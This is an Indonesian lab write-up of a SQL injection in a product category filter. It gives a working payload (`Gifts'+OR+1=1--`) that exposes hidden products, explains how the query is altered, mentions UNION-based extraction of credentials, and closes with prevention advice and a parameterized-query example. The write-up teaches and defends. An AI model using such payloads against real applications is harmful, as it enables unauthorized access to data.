# SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

**Topik:** SQL injection | **Level:** Apprentice | **Tanggal:** 2026-12-31

## Celahnya apa

SQL injection pada klausa `WHERE` di fitur filter kategori produk. Input dari parameter `category` langsung digabung ke query SQL tanpa parameterized query, sehingga kita bisa mengubah logika query untuk menampilkan produk yang belum dirilis (hidden data).

## Petunjuk awal

- Saat memilih kategori (mis. **Gifts**), URL berubah menjadi `/filter?category=Gifts`.
- Aplikasi memfilter data berdasarkan parameter query string tersebut langsung dari database.

## Yang kucoba

| No | Percobaan | Hasil |
|----|-----------|-------|
| 1 | Klik kategori **Gifts** (`GET /filter?category=Gifts`) | Hanya produk rilis di kategori `Gifts` yang tampil. |
| 2 | Ubah menjadi `GET /filter?category=Gifts'+OR+1=1--` (di browser/Burp) | Semua produk dari semua kategori tampil (termasuk yang belum dirilis) dan lab selesai. |

## Payload yang berhasil

```http
GET /filter?category=Gifts'+OR+1=1-- HTTP/1.1
```

## Kenapa berhasil

Query SQL asli yang dijalankan server kira-kira seperti:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Dengan input `Gifts' OR 1=1--`, query berubah menjadi:

```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

- `'` menutup string `'Gifts'` lebih awal.
- `OR 1=1` membuat kondisi `WHERE` selalu bernilai benar (`TRUE`).
- `--` mengomentari sisa query (`' AND released = 1`), sehingga pembatasan produk yang sudah dirilis diabaikan.

## Dampak di dunia nyata

- **Kebocoran data tersembunyi/sensitif:** data yang seharusnya tidak tampil ke publik bisa diekstrak seluruhnya.
- Pada SQL injection yang lebih lanjut, attacker dapat membaca tabel lain (kredensial, data user) lewat `UNION SELECT`, bahkan memodifikasi atau menghapus database.

## Cara mencegah

- Selalu gunakan **parameterized queries (prepared statements)** agar input user diperlakukan murni sebagai data, bukan bagian dari sintaks SQL.
- Terapkan prinsip **least privilege** pada akun database aplikasi.

```python
def get_products_by_category(cursor, category: str):
    # Aman: pakai placeholder parameter, bukan string concatenation/f-string
    cursor.execute(
        "SELECT * FROM products WHERE category = %s AND released = 1",
        (category,),
    )
    return cursor.fetchall()
```

## Pelajaran

- **Hal baru:** SQL injection terjadi ketika data user tercampur menjadi instruksi SQL; karakter `'`, `OR 1=1`, dan komentar `--` bisa mengubah logika klausa `WHERE`.
- **Yang akan kucek lebih dulu lain kali:** Pada parameter filter/pencarian (`category`, `q`, `id`, `sort`), uji dengan tanda kutip tunggal `'` untuk melihat apakah memicu error SQL atau perubahan jumlah hasil.
